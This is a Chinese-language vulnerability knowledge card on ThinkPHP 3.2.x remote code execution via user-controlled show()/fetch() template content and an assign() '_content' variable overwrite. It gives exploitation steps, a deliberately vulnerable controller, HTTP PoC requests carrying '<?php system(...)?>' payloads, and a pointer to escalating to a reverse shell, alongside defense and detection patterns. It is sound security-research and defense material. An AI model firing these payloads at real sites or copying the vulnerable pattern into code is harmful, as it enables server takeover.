---
id: web-php-framework-thinkphp32-show-fetch-content-eval-rce
title: ThinkPHP 3.2.x show()/fetch() 用户可控内容 RCE：原生 PHP 模板 eval 与 Think 引擎编译缓存 include（含 assign 覆盖 _content）
type: scenario
domain: web
path: web/php/framework
technique: thinkphp32-fetch-content-eval-rce
aliases:
- ThinkPHP show 命令执行
- ThinkPHP fetch content eval
- assign _content 变量覆盖
- TMPL_ENGINE_TYPE php 模板执行
- ThinkPHP 3.2.3 show 函数 RCE
tags:
- php
- thinkphp
- framework
- rce
- eval
- variable-overwrite
- extract
- template
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: ThinkPHP 3.2.3（原文复现版本）
verification:
  verified_by: verifier-V846
  verified_at: '2026-11-16T05:35:45+08:00'
  notes: 已对照原文全文与37张调试截图逐图核对：show()→View::display→View::fetch 链、TMPL_ENGINE_TYPE=php 下 extract(EXTR_OVERWRITE)+eval('?>'.$_content)、assign(_content/from) 变量覆盖到 eval 回显（图16/18/24）、默认 think 引擎 ParseTemplateBehavior::run→Template::fetch→Storage::load→File::load include 缓存文件链（图9-11/27-37）均与原文一致；_filename 日志包含场景已由既有卡覆盖，未重复建卡。未验证点：未自行复跑 PoC；affected_versions 维持原文复现版本 3.2.3 标记
---

## 一句话结论

在 ThinkPHP 3.2.x 中，只要业务控制器把用户输入当作“模板内容”传给 `$this->show($content)`（或通过 `assign()` 以 `_content` 为键覆盖同名局部变量），`View::fetch()` 在 `TMPL_ENGINE_TYPE=php`（原生 PHP 模板）配置下会直接执行 `eval('?>'.$content)`；在默认 Think 模板引擎下则把这段 content 编译成 runtime 缓存文件后由 `Storage::load()` include，两条路径都让用户内容里的 `<?php ... ?>` 变成任意 PHP 代码执行。

## 原理

- **show() 把内容当模板**：3.2.x 的 `Controller::show($content,...)` 实际调用 `$this->view->display('', $charset, $contentType, $content, $prefix)`，`display()` 再调用 `View::fetch($templateFile='', $content, $prefix)`。也就是说 `show()` 的第二个“路径”是模板内容本身，而不是模板文件名。
- **fetch 的原生 PHP 模板分支**：`fetch()` 中 `if(empty($content))` 为假时跳过模板文件解析，直接进入 `ob_start()` 后的引擎判断：
  ```php
  if('php' == strtolower(C('TMPL_ENGINE_TYPE'))) {  // 使用PHP原生模板
      $_content = $content;
      extract($this->tVar, EXTR_OVERWRITE);
      empty($_content) ? include $templateFile : eval('?>'.$_content);
  }
  ```
  `eval('?>'.$content)` 先退出 PHP 模式，content 中出现的 `<?php ... ?>` 会重新进入 PHP 并执行。因此任何能被拼进 `show()` 内容参数的用户输入都是代码执行点。
- **assign 双参数变体**：若控制器写成 `$this->assign($_GET['name'], $_GET['from']); $this->display('index');`，`View::assign($name,$value)` 会执行 `$this->tVar[$name] = $value`。当 `name=_content` 时，`$this->tVar['_content']` 即攻击者 payload；随后 `fetch()` 里 `extract($this->tVar, EXTR_OVERWRITE)` 用数组键覆盖局部变量 `$_content`，原本为空的 `$_content` 变成 payload，同样落入 `eval('?>'.$content)`。这是“模板变量名与局部变量撞名 + extract 覆盖”的典型变量覆盖。
- **默认 Think 模板引擎分支**：`TMPL_ENGINE_TYPE` 非 php 时，`fetch()` 组装 `$params = ['var'=>tVar,'file'=>$templateFile,'content'=>$content,'prefix'=>$prefix]` 并 `Hook::listen('view_parse',$params)`；`Hook::exec` 实例化 `Behavior\ParseTemplateBehavior` 并调用 `run()`。`run()` 取 `$_content = empty($data['content']) ? $data['file'] : $data['content']`，用 `CACHE_PATH . prefix . md5($_content) . TMPL_CACHFILE_SUFFIX` 作为模板缓存名，缓存未命中时 `$tpl->fetch($_content, $data['var'], $data['prefix'])` 把 content 当模板源码编译写入 runtime 缓存，再经 `Storage::load` → `File::load($_filename,$vars)` 的 `include $_filename` 执行；模板源码中的 PHP 代码原样保留在缓存文件中，因此同样构成 RCE。
- **成立边界**：`show()` 是 protected 方法，漏洞不在框架默认路由，而在业务代码把 `$_GET`/`$_POST` 等外部输入直接拼进 `show()` 的内容参数（或用用户可控的 `assign` 键值对进入 `tVar`），再配合 `TMPL_ENGINE_TYPE=php`（eval 路）或 runtime 缓存目录可写（编译缓存路）。

## 触发条件

- 目标为 ThinkPHP 3.2.x（原文复现于 3.2.3，PHP 7.0.9）。
- 控制器存在 `show($userInput)`、`display('', ..., $userInput)` 或 `assign($userKey, $userValue) + display()` 等把用户输入当模板内容的写法。
- eval 路径要求 `TMPL_ENGINE_TYPE` 被配置为 `php`；默认 `think` 引擎则走编译缓存 include，要求 `Application/Runtime/Cache` 等缓存目录对 Web 进程可写。
- 攻击者能向内容参数注入 `<?php ... ?>` 且未被业务过滤。

## 利用步骤

1. 找到把请求参数拼进 `show()` 内容的入口，观察返回页面是否原样带入该值（如“注入点：xxx”）。
2. 发送 `?n=<?php system('whoami');?>`，页面“注入点”处回显命令结果即 RCE 成功。
3. 若为 `assign($a,$b)` 双参数可控，发送 `?name=_content&from=<?php phpinfo()?>`，让 `_content` 覆盖 fetch 的局部变量。
4. 默认模板引擎下 payload 会被写入 `Application/Runtime/Cache/<md5(content)>.php` 后 include，同样执行；可用来判断目标引擎类型。
5. 成功后替换为写文件/反弹 shell 等命令。

## PoC

漏洞控制器（原文 2.1）：

```php
<?php
namespace Home\Controller;
use Think\Controller;

class IndexController extends Controller {
    public function index($n = '') {
        $this->show('<style>...</style><div><h2>Thinkphp3.2.3 show函数命令执行</h2><p>注入点：'.$n.'</p></div>', 'utf-8');
    }
}
```

请求：

```http
GET /index.php/home/index/index?n=<?php system("whoami");?> HTTP/1.1
Host: target
```

assign 双参数变体（原文 2.2 前半）：

```php
public function index() {
    $a = $_GET['name'];
    $b = $_GET['from'];
    $this->assign($a, $b);
    $this->display('index');
}
```

```http
GET /?name=_content&from=<?php phpinfo()?> HTTP/1.1
Host: target
```

## 变体与关联

- 同一 `fetch()` 的 `extract($this->tVar, EXTR_OVERWRITE)` 还能覆盖 `$templateFile` 等局部变量；`_filename` 版本进入 `File::load` 的 include 而非 eval，见 [[web-php-framework-thinkphp32-assign-filename-extract-overwrite-include]]。
- `ParseTemplateBehavior` 按 `md5(content)` 加载缓存文件的机制还可被 cache 选项覆盖利用，见 [[web-php-framework-thinkphp32-cache-option-template-cache-include-rce]]。
- ThinkPHP 5.x 的同类“用户可控模板”入口是 `view($userInput)`，见 [[web-php-file-inclusion-thinkphp-view-template]]；TP5 display 模板源码注入见 [[web-php-framework-thinkphp-view-display-template-source-injection]]。
- 通用原理：框架把用户数据当模板源码，且“原生 PHP 模板”模式下用 eval/编译缓存 include 执行，任何内容拼接点都会升级为代码执行。

## 检测与防御

- 业务代码禁止把 `$_GET`/`$_POST`/`$_REQUEST` 等外部输入作为 `show()`/`display()` 的内容参数或 `assign()` 的键值；模板内容必须是开发者静态定义的字符串。
- 生产环境保持默认 `TMPL_ENGINE_TYPE=think` 并禁止运行时切换为 php，且对模板源码中的 `<?php` 原生标签禁用（`TMPL_DENY_PHP`）。
- runtime 缓存目录移出 Web 根、Web 用户只读或禁止写入模板源码；限制 `Application/Runtime` 权限。
- 检测：请求参数中出现 `<?php`、`<?=`、`system(`、`phpinfo(` 等模板注入特征；控制器 `show(`/`assign(` 调用链中出现用户输入；runtime 缓存目录短时间内新增与请求内容 md5 对应的 php 文件。
